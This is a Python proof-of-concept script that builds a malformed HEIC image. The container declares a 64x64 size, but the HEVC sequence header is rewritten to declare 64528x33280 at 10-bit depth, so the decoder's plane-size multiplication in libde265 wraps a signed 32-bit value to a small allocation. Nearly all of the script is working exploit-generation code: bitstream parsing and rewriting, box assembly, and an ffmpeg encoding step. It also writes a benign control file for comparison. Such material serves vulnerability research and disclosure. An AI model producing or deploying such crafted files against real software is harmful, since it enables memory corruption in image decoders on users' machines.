#!/usr/bin/env python3
"""Craft a HEIC whose container size is small but whose HEVC SPS is not.

The container ispe box stays inside libheif's image-size limit. The sequence
header is a real 10-bit frame (two bytes per sample) whose height times
bytes-per-line wraps a signed 32-bit multiply to a small positive size.
"""
import struct
import subprocess
import sys
from pathlib import Path

# Multiples of the minimum coding-block size. height * width * 2 == 2**32 + 16384.
WIDTH = 64528
HEIGHT = 33280
CONTAINER_EDGE = 64


class BitReader:
    def __init__(self, data: bytes):
        self.data = data
        self.bit = 0

    def bits_left(self):
        return len(self.data) * 8 - self.bit

    def u(self, n):
        v = 0
        for _ in range(n):
            if self.bit >= len(self.data) * 8:
                raise EOFError("truncated rbsp")
            v = (v << 1) | ((self.data[self.bit // 8] >> (7 - (self.bit % 8))) & 1)
            self.bit += 1
        return v

    def ue(self):
        zeros = 0
        while self.u(1) == 0:
            zeros += 1
            if zeros > 32:
                raise ValueError("exp-golomb too long")
        return (1 << zeros) - 1 + (self.u(zeros) if zeros else 0)


class BitWriter:
    def __init__(self):
        self.bits = []

    def u(self, n, v):
        for i in range(n - 1, -1, -1):
            self.bits.append((v >> i) & 1)

    def ue(self, v):
        v += 1
        width = v.bit_length() - 1
        self.u(width, 0)
        self.u(width + 1, v)

    def rbsp(self) -> bytes:
        self.u(1, 1)
        while len(self.bits) % 8:
            self.u(1, 0)
        out = bytearray()
        for i in range(0, len(self.bits), 8):
            b = 0
            for bit in self.bits[i : i + 8]:
                b = (b << 1) | bit
            out.append(b)
        return bytes(out)


def ebsp_to_rbsp(ebsp: bytes) -> bytes:
    out = bytearray()
    zeros = 0
    for b in ebsp:
        if zeros >= 2 and b == 0x03:
            zeros = 0
            continue
        out.append(b)
        zeros = zeros + 1 if b == 0 else 0
    return bytes(out)


def rbsp_to_ebsp(rbsp: bytes) -> bytes:
    out = bytearray()
    zeros = 0
    for b in rbsp:
        if zeros >= 2 and b <= 0x03:
            out.append(0x03)
            zeros = 0
        out.append(b)
        zeros = zeros + 1 if b == 0 else 0
    return bytes(out)


def split_annexb(data: bytes):
    positions = []
    i = 0
    while i < len(data) - 3:
        if data[i : i + 4] == b"\x00\x00\x00\x01":
            positions.append(i + 4)
            i += 4
        elif data[i : i + 3] == b"\x00\x00\x01":
            positions.append(i + 3)
            i += 3
        else:
            i += 1
    nals = []
    for n, start in enumerate(positions):
        end = positions[n + 1] if n + 1 < len(positions) else len(data)
        # back up over the next start code's leading zeros, which are not in this NAL
        if n + 1 < len(positions):
            sc = positions[n + 1]
            # start stored is after the start code; find the 00 00 01
            raw_end = end
            # the next NAL's start code begins before `end` which is the next payload start
            # we already set end to the next payload start, so strip the start code bytes
            # by scanning backward
            look = data[max(0, end - 4) : end]
            if look.endswith(b"\x00\x00\x00\x01") or data[end - 4 : end] == b"\x00\x00\x00\x01":
                raw_end = end - 4
            elif data[end - 3 : end] == b"\x00\x00\x01":
                raw_end = end - 3
            else:
                raw_end = end
            # wait, `end` IS the next payload start, so the start code is immediately before it
            if data[end - 4 : end] == b"\x00\x00\x00\x01":
                raw_end = end - 4
            elif data[end - 3 : end] == b"\x00\x00\x01":
                raw_end = end - 3
            nals.append(data[start:raw_end])
        else:
            nals.append(data[start:].rstrip(b"\x00"))
    return nals


def parse_profile(br: BitReader):
    profile = {
        "space": br.u(2),
        "tier": br.u(1),
        "idc": br.u(5),
        "compat": [br.u(1) for _ in range(32)],
        "progressive": br.u(1),
        "interlaced": br.u(1),
        "non_packed": br.u(1),
        "frame_only": br.u(1),
        "reserved44": br.u(44),
        "level": br.u(8),
    }
    return profile


def write_profile(bw: BitWriter, profile):
    bw.u(2, profile["space"])
    bw.u(1, profile["tier"])
    bw.u(5, profile["idc"])
    for flag in profile["compat"]:
        bw.u(1, flag)
    bw.u(1, profile["progressive"])
    bw.u(1, profile["interlaced"])
    bw.u(1, profile["non_packed"])
    bw.u(1, profile["frame_only"])
    bw.u(44, profile["reserved44"])
    bw.u(8, profile["level"])


def parse_sps(nal: bytes):
    if (nal[0] >> 1) & 0x3F != 33:
        raise ValueError("not an SPS")
    br = BitReader(ebsp_to_rbsp(nal[2:]))
    sps = {
        "vps_id": br.u(4),
        "max_sub_layers": br.u(3) + 1,
        "temporal_nesting": br.u(1),
    }
    sps["profile"] = parse_profile(br)
    sub = []
    for _ in range(sps["max_sub_layers"] - 1):
        sub.append((br.u(1), br.u(1)))
    sps["sub_present"] = sub
    if sps["max_sub_layers"] > 1:
        br.u(2 * (8 - (sps["max_sub_layers"] - 1)))
    sps["sub_layers"] = [parse_profile(br) for present in sub if any(present)]
    # profile_data::read skips the body when both flags are 0. Re-parse properly.
    return br, sps


def parse_sps_full(nal: bytes):
    if (nal[0] >> 1) & 0x3F != 33:
        raise ValueError("not an SPS")
    br = BitReader(ebsp_to_rbsp(nal[2:]))
    sps = {}
    sps["vps_id"] = br.u(4)
    sps["max_sub_layers_minus1"] = br.u(3)
    max_sub = sps["max_sub_layers_minus1"] + 1
    sps["temporal_nesting"] = br.u(1)
    sps["profile"] = parse_profile(br)
    sps["sub_flags"] = [(br.u(1), br.u(1)) for _ in range(max_sub - 1)]
    if max_sub > 1:
        sps["sub_reserved"] = br.u(2 * (8 - (max_sub - 1)))
    else:
        sps["sub_reserved"] = 0
    sps["sub_profiles"] = []
    for prof, lev in sps["sub_flags"]:
        layer = {}
        if prof:
            layer["profile"] = parse_profile_body_without_level(br)
        if lev:
            layer["level"] = br.u(8)
        sps["sub_profiles"].append(layer)
    sps["sps_id"] = br.ue()
    sps["chroma"] = br.ue()
    sps["separate_colour_plane"] = br.u(1) if sps["chroma"] == 3 else 0
    sps["width"] = br.ue()
    sps["height"] = br.ue()
    sps["conformance"] = br.u(1)
    if sps["conformance"]:
        sps["conf"] = [br.ue() for _ in range(4)]
    sps["bit_depth_luma"] = br.ue() + 8
    sps["bit_depth_chroma"] = br.ue() + 8
    sps["log2_max_poc_lsb"] = br.ue() + 4
    sps["sub_layer_ordering"] = br.u(1)
    first = 0 if sps["sub_layer_ordering"] else max_sub - 1
    sps["ordering"] = []
    for _ in range(first, max_sub):
        sps["ordering"].append((br.ue(), br.ue(), br.ue()))
    sps["log2_min_cb"] = br.ue() + 3
    sps["log2_diff_cb"] = br.ue()
    sps["log2_min_tb"] = br.ue() + 2
    sps["log2_diff_tb"] = br.ue()
    sps["max_trafo_inter"] = br.ue()
    sps["max_trafo_intra"] = br.ue()
    sps["scaling_list"] = br.u(1)
    if sps["scaling_list"]:
        raise SystemExit("SPS scaling list is present; encoder settings must disable it")
    sps["amp"] = br.u(1)
    sps["sao"] = br.u(1)
    sps["pcm"] = br.u(1)
    if sps["pcm"]:
        raise SystemExit("SPS PCM is enabled; encoder settings must disable it")
    sps["num_st_rps"] = br.ue()
    if sps["num_st_rps"]:
        raise SystemExit(f"SPS has {sps['num_st_rps']} short-term RPS; encoder must emit none")
    sps["long_term"] = br.u(1)
    if sps["long_term"]:
        raise SystemExit("long-term refs present")
    sps["temporal_mvp"] = br.u(1)
    sps["strong_intra"] = br.u(1)
    sps["vui"] = br.u(1)
    # The rewritten SPS drops VUI and any extension. The slice header does not
    # depend on them, and libde265 allocates the plane from the picture size
    # above, before it would consult VUI.
    return sps


def parse_profile_body_without_level(br):
    return parse_profile(br)


def write_sps(sps) -> bytes:
    bw = BitWriter()
    bw.u(4, sps["vps_id"])
    bw.u(3, sps["max_sub_layers_minus1"])
    bw.u(1, sps["temporal_nesting"])
    write_profile(bw, sps["profile"])
    max_sub = sps["max_sub_layers_minus1"] + 1
    for prof, lev in sps["sub_flags"]:
        bw.u(1, prof)
        bw.u(1, lev)
    if max_sub > 1:
        bw.u(2 * (8 - (max_sub - 1)), sps["sub_reserved"])
    for layer, (prof, lev) in zip(sps["sub_profiles"], sps["sub_flags"]):
        if prof:
            write_profile(bw, layer["profile"])
        elif lev:
            bw.u(8, layer["level"])
    bw.ue(sps["sps_id"])
    bw.ue(sps["chroma"])
    if sps["chroma"] == 3:
        bw.u(1, sps["separate_colour_plane"])
    bw.ue(sps["width"])
    bw.ue(sps["height"])
    bw.u(1, sps["conformance"])
    if sps["conformance"]:
        for v in sps["conf"]:
            bw.ue(v)
    bw.ue(sps["bit_depth_luma"] - 8)
    bw.ue(sps["bit_depth_chroma"] - 8)
    bw.ue(sps["log2_max_poc_lsb"] - 4)
    bw.u(1, sps["sub_layer_ordering"])
    for a, b, c in sps["ordering"]:
        bw.ue(a)
        bw.ue(b)
        bw.ue(c)
    bw.ue(sps["log2_min_cb"] - 3)
    bw.ue(sps["log2_diff_cb"])
    bw.ue(sps["log2_min_tb"] - 2)
    bw.ue(sps["log2_diff_tb"])
    bw.ue(sps["max_trafo_inter"])
    bw.ue(sps["max_trafo_intra"])
    bw.u(1, sps["scaling_list"])
    bw.u(1, sps["amp"])
    bw.u(1, sps["sao"])
    bw.u(1, sps["pcm"])
    bw.ue(sps["num_st_rps"])
    bw.u(1, sps["long_term"])
    bw.u(1, sps["temporal_mvp"])
    bw.u(1, sps["strong_intra"])
    bw.u(1, 0)  # no VUI
    bw.u(1, 0)  # no extension
    rbsp = bw.rbsp()
    header = bytes([sps_nal_header_byte0(), 0x01])
    return header + rbsp_to_ebsp(rbsp)


def sps_nal_header_byte0():
    # forbidden 0, nal_unit_type 33, nuh_layer_id high bits 0
    return (33 << 1) & 0x7E


def box(typ: bytes, payload: bytes) -> bytes:
    return struct.pack(">I4s", 8 + len(payload), typ) + payload


def fullbox(typ: bytes, version: int, flags: int, payload: bytes) -> bytes:
    return box(typ, struct.pack(">I", (version << 24) | flags) + payload)


def build_hvcc(vps: bytes, sps: bytes, pps: bytes, bit_depth: int) -> bytes:
    def nal_array(nal_type, units):
        body = struct.pack(">B", nal_type & 0x3F) + struct.pack(">H", len(units))
        for unit in units:
            body += struct.pack(">H", len(unit)) + unit
        return body

    # general_profile_idc 1 (Main), compatibility bit 1, level 153 (5.1) so large
    # frames are not rejected by a level check in the container. libde265 does not
    # enforce level for the plane allocation.
    header = bytearray()
    header.append(1)  # configurationVersion
    header.append(1)  # profile_space 0, tier 0, profile_idc 1
    header += b"\x60\x00\x00\x00"  # compatibility flags: bit 1 and bit 2
    header += b"\x00" * 6
    header.append(153)  # level 5.1
    header += struct.pack(">H", 0xF000)  # min_spatial_segmentation_idc
    header.append(0xFC)  # parallelism
    header.append(0xFC | 1)  # chroma 4:2:0
    header.append(0xF8 | ((bit_depth - 8) & 7))
    header.append(0xF8 | ((bit_depth - 8) & 7))
    header += struct.pack(">H", 0)  # avg frame rate
    # constantFrameRate 0, numTemporalLayers 1, nested 1, lengthSizeMinusOne 3
    header.append((1 << 3) | (1 << 2) | 3)
    arrays = nal_array(32, [vps]) + nal_array(33, [sps]) + nal_array(34, [pps])
    header.append(3)
    return bytes(header) + arrays


def build_heic(vps, sps, pps, slices, bit_depth) -> bytes:
    hvcc = build_hvcc(vps, sps, pps, bit_depth)
    sample = b"".join(struct.pack(">I", len(s)) + s for s in slices)
    # placeholder offset patched after the file prefix is known
    ispe = fullbox(b"ispe", 0, 0, struct.pack(">II", CONTAINER_EDGE, CONTAINER_EDGE))
    hvcc_box = box(b"hvcC", hvcc)
    ipco = box(b"ipco", ispe + hvcc_box)
    # ipma version 0: entry_count uint32, item_ID uint16, assoc count, 1-byte entries
    # property index 1 = ispe, index 2 = hvcC, essential bit set on both
    ipma = fullbox(
        b"ipma",
        0,
        0,
        struct.pack(">IH", 1, 1) + bytes([2, 0x81, 0x82]),
    )
    iprp = box(b"iprp", ipco + ipma)
    hdlr = fullbox(b"hdlr", 0, 0, struct.pack(">I4s", 0, b"pict") + b"\x00" * 12 + b"\x00")
    pitm = fullbox(b"pitm", 0, 0, struct.pack(">H", 1))
    infe = fullbox(b"infe", 2, 0, struct.pack(">HH4s", 1, 0, b"hvc1") + b"\x00")
    iinf = fullbox(b"iinf", 0, 0, struct.pack(">H", 1) + infe)
    # iloc with a zero offset, patched below
    iloc_body = struct.pack(">BBH", 0x44, 0x00, 1) + struct.pack(">HHHII", 1, 0, 1, 0, len(sample))
    iloc = fullbox(b"iloc", 0, 0, iloc_body)
    meta = fullbox(b"meta", 0, 0, hdlr + pitm + iloc + iinf + iprp)
    ftyp = box(b"ftyp", b"mif1" + struct.pack(">I", 0) + b"mif1heic")
    prefix = ftyp + meta
    mdat = box(b"mdat", sample)
    # extent offset is absolute file offset of the sample
    sample_offset = len(prefix) + 8
    # find iloc extent offset field: it is the 0 we wrote. Patch the unique 8 zero-then-length pattern.
    needle = struct.pack(">II", 0, len(sample))
    at = prefix.find(needle)
    if at < 0:
        raise RuntimeError("iloc extent placeholder missing")
    prefix = prefix[:at] + struct.pack(">II", sample_offset, len(sample)) + prefix[at + 8 :]
    return prefix + mdat


def encode_tiny(work: Path) -> bytes:
    src = work / "tiny.yuv"
    dst = work / "tiny.hevc"
    # 10-bit samples occupy two bytes in libde265, which is what makes
    # height * bytes-per-line exceed 2^32 for the dimensions above.
    yuv = bytes([0, 2]) * (CONTAINER_EDGE * CONTAINER_EDGE * 3 // 2)
    src.write_bytes(yuv)
    cmd = [
        "ffmpeg",
        "-y",
        "-f",
        "rawvideo",
        "-pix_fmt",
        "yuv420p10le",
        "-s",
        f"{CONTAINER_EDGE}x{CONTAINER_EDGE}",
        "-r",
        "1",
        "-i",
        str(src),
        "-c:v",
        "libx265",
        "-x265-params",
        "keyint=1:min-keyint=1:bframes=0:no-sao=1:sao=0:info=0:hrd=0:aud=0:repeat-headers=1",
        "-frames:v",
        "1",
        "-f",
        "hevc",
        str(dst),
    ]
    subprocess.run(cmd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return dst.read_bytes()


def main():
    work = Path(sys.argv[1] if len(sys.argv) > 1 else "/tmp/poc")
    work.mkdir(parents=True, exist_ok=True)
    nals = split_annexb(encode_tiny(work))
    by_type = {}
    slices = []
    for nal in nals:
        if len(nal) < 2:
            continue
        typ = (nal[0] >> 1) & 0x3F
        by_type.setdefault(typ, []).append(nal)
        if typ in (0, 1, 19, 20, 21):
            slices.append(nal)
    sps = parse_sps_full(by_type[33][0])
    print("original sps", {k: sps[k] for k in ("width", "height", "bit_depth_luma", "chroma", "log2_min_cb", "log2_diff_cb", "sao", "num_st_rps", "vui")})
    if sps["width"] % (1 << sps["log2_min_cb"]) or sps["height"] % (1 << sps["log2_min_cb"]):
        raise SystemExit("encoder alignment unexpected")
    if WIDTH % (1 << sps["log2_min_cb"]) or HEIGHT % (1 << sps["log2_min_cb"]):
        raise SystemExit("target size is not a multiple of MinCbSizeY")
    sps["width"] = WIDTH
    sps["height"] = HEIGHT
    sps["conformance"] = 0
    if sps["bit_depth_luma"] < 9 or sps["bit_depth_chroma"] < 9:
        raise SystemExit("encoder did not produce a multi-byte sample depth")
    new_sps = write_sps(sps)
    # round-trip check
    check = parse_sps_full(new_sps)
    assert check["width"] == WIDTH and check["height"] == HEIGHT
    assert check["bit_depth_luma"] == sps["bit_depth_luma"]
    prod = HEIGHT * WIDTH * ((sps["bit_depth_luma"] + 7) // 8)
    wrapped = prod % (1 << 32)
    if wrapped >= 1 << 31:
        raise SystemExit(f"wrapped size {wrapped} is negative as a signed 32-bit value")
    print(f"plane bytes {prod} wraps to {wrapped}")
    vps = by_type[32][0]
    pps = by_type[34][0]
    annexb = b"\x00\x00\x00\x01" + vps + b"\x00\x00\x00\x01" + new_sps + b"\x00\x00\x00\x01" + pps
    for sl in slices:
        annexb += b"\x00\x00\x00\x01" + sl
    (work / "crafted.hevc").write_bytes(annexb)
    depth = sps["bit_depth_luma"]
    heic = build_heic(vps, new_sps, pps, slices, depth)
    out = work / "crafted.heic"
    out.write_bytes(heic)
    benign = build_heic(vps, by_type[33][0], pps, slices, depth)
    (work / "benign.heic").write_bytes(benign)
    print("wrote", out, "bytes", len(heic))


if __name__ == "__main__":
    main()
